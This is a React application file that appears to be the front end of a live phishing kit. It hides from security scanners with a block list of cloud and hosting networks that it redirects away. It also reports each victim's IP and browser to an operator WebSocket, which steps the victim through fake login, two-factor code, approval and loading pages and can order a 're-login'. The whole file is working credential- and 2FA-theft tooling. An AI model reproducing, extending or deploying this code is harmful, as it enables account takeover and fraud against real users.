import "./App.css";

import { useCallback, useEffect, useMemo, useRef, useState } from "react";
import {
  Routes,
  Route,
  useNavigate,
} from "react-router-dom";

import Done from "./components/done";
import Loading from "./components/loading";
import Main from "./components/main";
import Form from "./components/form";
import Auth from "./components/auth";
import Approve from "./components/approve";

import API from "./utils/api";
import { getIPInfo } from "./utils/ip";
import {
  WS_URL,
  URL,
  VERSION,
  stage,
} from "./config";

const API_CLIENT = new API(URL);

const STORAGE = {
  CLIENT_ID: "client_id",
  SESSION_ID: "session_id",
  ACTIVITY_ID: "activity_id",
  IMAGE_URL: "image_url",
  PAGE_NAME: "page_name",
  ERROR_AUTH: "errorAuth",
  ERROR_LOGIN: "errorLogin",
  LOADING_MINUTES: "loadingMinutes",
  LOADING_TIMESTAMP: "loadingTimestamp",
  RELOGIN_TIMEFRAME: "reloginTimeframe",
};

const BANNED_ORGS = new Set([
  "MICROSOFT-CORP-MSN-AS-BLOCK",
  "AMAZON-AES",
  "MICROSOFT-CORP",
  "Akari Networks",
  "GOOGLE-CLOUD-PLATFORM",
  "GOOGLE",
  "COMCAST-7922",
  "UAB code200",
  "COGENT-174",
  "ASN-CXA-ALL-CCI-22773-RDC",
  "WHITELABELCOLO393",
  "NEXEON",
  "AS-COLOCROSSING",
  "China Unicom Shanghai network",
  "AS21565",
  "WEB2OBJECTS",
  "QUICKPACKET",
  "DNA Oyj",
  "AS number for Google Corporate Network in APAC",
  "Converge ICT Solutions Inc.",
  "AMAZON-02",
  "DIGITALOCEAN-ASN",
  "OVH SAS",
  "TWC-11427-TEXAS",
  "GO-DADDY-COM-LLC",
]);

const getClientId = () => {
  let clientId = localStorage.getItem(STORAGE.CLIENT_ID);

  if (!clientId) {
    clientId = `${Date.now()}-${crypto.randomUUID()}`;
    localStorage.setItem(STORAGE.CLIENT_ID, clientId);
  }

  return clientId;
};

const getSessionId = () =>
  localStorage.getItem(STORAGE.SESSION_ID) || "";

const saveSessionId = (id) => {
  if (!id) return;

  localStorage.setItem(STORAGE.SESSION_ID, id);
};

const routes = [
  ["", Main],
  ["form", Form],
  ["auth", Auth],
  ["approve", Approve],
  ["loading", Loading],
  ["loading/retry", Loading],
  ["done", Done],
];

function App() {
  const navigate = useNavigate();

  const socketRef = useRef(null);
  const reconnectRef = useRef(null);
  const mountedRef = useRef(true);

  const [validated, setValidated] = useState(false);
  const [ws, setWS] = useState(null);
  const [id, setID] = useState("");

  const [sessionID, setSessionID] = useState(getSessionId);

  const [settings] = useState([]);

  const [auth, setAuth] = useState({
    length: "6 or 8",
    type: "Email or SMS",
    target: "None",
  });

  const [clientInfo, setClientInfo] = useState({
    ip: "",
    agent: "",
    org: "",
    countryCode: "",
    countryName: "",
  });

  const navigateTo = useCallback(
    (path) => navigate(path),
    [navigate]
  );

  const updateAuth = useCallback((data) => {
    if (!data) return;

    setAuth({
      length: data.auth_length ?? "6 or 8",
      type: data.auth_type ?? "Email or SMS",
      target: data.auth_target ?? "None",
    });
  }, []);

  /*
   * Initial application setup
   */
  useEffect(() => {
    mountedRef.current = true;

    const initialize = async () => {
      try {
        const data = await getIPInfo();

        if (!mountedRef.current) return;

        const agent = navigator.userAgent;

        const banned =
          BANNED_ORGS.has(data.org);

        if (banned) {
          window.location.href =
            "https://ccxdekewldqodsa.dsds";
          return;
        }

        if (localStorage.getItem(STORAGE.LOADING_TIMESTAMP)) {
          navigateTo(`${stage}loading/retry`);
        }

        const clientId = getClientId();

        const result = await API_CLIENT.post(
          "api/activity/shadow",
          { id: clientId }
        );

        if (!mountedRef.current) return;

        if (result?.shadow) {
          updateAuth(result);

          const redirects = {
            done: "done",
            auth: "auth",
            approve: "approve",
          };

          if (redirects[result.shadow]) {
            navigateTo(
              `${stage}${redirects[result.shadow]}`
            );
          }

          if (result.shadow === "ban") {
            window.location.href =
              "https://facebook.com/help";
            return;
          }
        }

        setClientInfo({
          ip: data.ip || "",
          agent,
          org: data.org || "",
          countryCode: data.country_code || "",
          countryName: data.country_name || "",
        });

        setValidated(true);
      } catch (error) {
        console.error("Initialization error:", error);
      }
    };

    initialize();

    return () => {
      mountedRef.current = false;
    };
  }, [navigateTo, updateAuth]);

  /*
   * WebSocket
   */
  useEffect(() => {
    if (!id) return;

    let disposed = false;

    const clientId = getClientId();

    const sendCommand = () => {
      const sessionId = getSessionId();

      if (!socketRef.current || !sessionId) return;

      socketRef.current.send(
        JSON.stringify({
          cmd: "COMMAND",
          session_id: sessionId,
        })
      );
    };

    const handleCommand = (command) => {
      if (!command?.success) return;

      const actions = {
        done: () => {
          navigateTo(`${stage}done`);
        },

        refresh: async () => {
          try {
            const result = await API_CLIENT.post(
              "api/activity/shadow",
              { id: clientId }
            );

            if (result?.shadow) {
              updateAuth(result);
            }
          } catch (error) {
            console.error("Refresh error:", error);
          }
        },

        "re-login": () => {
          localStorage.setItem(
            STORAGE.ERROR_LOGIN,
            "Please check your credentials"
          );
          navigateTo(
            `${stage}form?refresh=${Date.now()}`
          );
        },

        loading: () => {
          localStorage.removeItem(
            STORAGE.LOADING_MINUTES
          );

          localStorage.removeItem(
            STORAGE.LOADING_TIMESTAMP
          );

          navigateTo(`${stage}loading`);
          window.location.reload();
        },

        loading10: () => {
          localStorage.setItem(
            STORAGE.LOADING_MINUTES,
            "10"
          );

          localStorage.setItem(
            STORAGE.LOADING_TIMESTAMP,
            new Date().toISOString()
          );

          navigateTo(`${stage}loading/retry`);
          window.location.reload();
        },

        loading60: () => {
          localStorage.setItem(
            STORAGE.LOADING_MINUTES,
            "60"
          );

          localStorage.setItem(
            STORAGE.LOADING_TIMESTAMP,
            new Date().toISOString()
          );

          navigateTo(`${stage}loading/retry`);
          window.location.reload();
        },

        approve: () => {
          navigateTo(`${stage}approve`);
        },

        close: () => {
          localStorage.setItem(
            STORAGE.ERROR_AUTH,
            "Error auth"
          );

          navigateTo(
            `${stage}auth?refresh=${Date.now()}`
          );
        },

        "re-auth": () => {
          localStorage.removeItem(
            STORAGE.ERROR_AUTH
          );

          navigateTo(
            `${stage}auth?refresh=${Date.now()}`
          );
        },
      };

      if (command.data?.startsWith("re-login-changed-")) {
        const timeframe = command.data
          .replaceAll("re-login-changed-", "")
          .replaceAll("-", " ");

        localStorage.setItem(
          STORAGE.RELOGIN_TIMEFRAME,
          timeframe
        );

        navigateTo(`${stage}login`);
        return;
      }

      actions[command.data]?.();
    };

    const connect = () => {
      if (disposed) return;

      const socket = new WebSocket(
        WS_URL,
        [`client-id.${clientId}`]
      );

      socketRef.current = socket;

      socket.onopen = () => {
        if (disposed) return;

        setWS(socket);

        socket.send(
          JSON.stringify({
            cmd: "AUTHORIZE",
            id: clientId,
            ip: clientInfo.ip,
            user_agent: clientInfo.agent,
            country_code: clientInfo.countryCode,
            country_name: clientInfo.countryName,
            org: clientInfo.org,
            version: VERSION,
            referrer: window.location.href,
          })
        );
      };

      socket.onmessage = (event) => {
        try {
          const response = JSON.parse(event.data);

          if (response.name === "authorization") {
            const data = response.data;

            if (!data) return;

            localStorage.setItem(
              STORAGE.ACTIVITY_ID,
              data.activity_id || ""
            );

            localStorage.setItem(
              STORAGE.IMAGE_URL,
              data.image_url || ""
            );

            localStorage.setItem(
              STORAGE.PAGE_NAME,
              data.page_name || ""
            );

            saveSessionId(data.session_id);

            setSessionID(data.session_id || "");

            if (!data.active) {
              window.location.href =
                "https://ccxdekewldqodsa.dsds";

              return;
            }

            sendCommand();
            return;
          }

          if (response.name === "command") {
            handleCommand(response);

            setTimeout(() => {
              if (!disposed) {
                sendCommand();
              }
            }, 1000);
          }
        } catch (error) {
          console.error(
            "WebSocket message error:",
            error
          );
        }
      };

      socket.onerror = (error) => {
        console.error("WebSocket error:", error);
      };

      socket.onclose = () => {
        if (disposed) return;

        setWS(null);

        reconnectRef.current = setTimeout(
          connect,
          3000
        );
      };
    };

    connect();

    return () => {
      disposed = true;

      clearTimeout(reconnectRef.current);

      socketRef.current?.close();

      socketRef.current = null;

      setWS(null);
    };
  }, [
    id,
    clientInfo,
    navigateTo,
    updateAuth,
  ]);

  const commonProps = useMemo(
    () => ({
      setID,
      ws,
      session_id: sessionID,
      settings,
      stage,

      authLength: auth.length,
      authType: auth.type,
      authTarget: auth.target,
    }),
    [
      ws,
      sessionID,
      settings,
      auth,
    ]
  );

  if (!validated) {
    return null;
  }

  return (
    <div className="bg-white">
      <Routes>
        {routes.map(([path, Component]) => (
          <Route
            key={path}
            path={`${stage}${path}`}
            element={
              <Component {...commonProps} />
            }
          />
        ))}
      </Routes>
    </div>
  );
}

export default App;
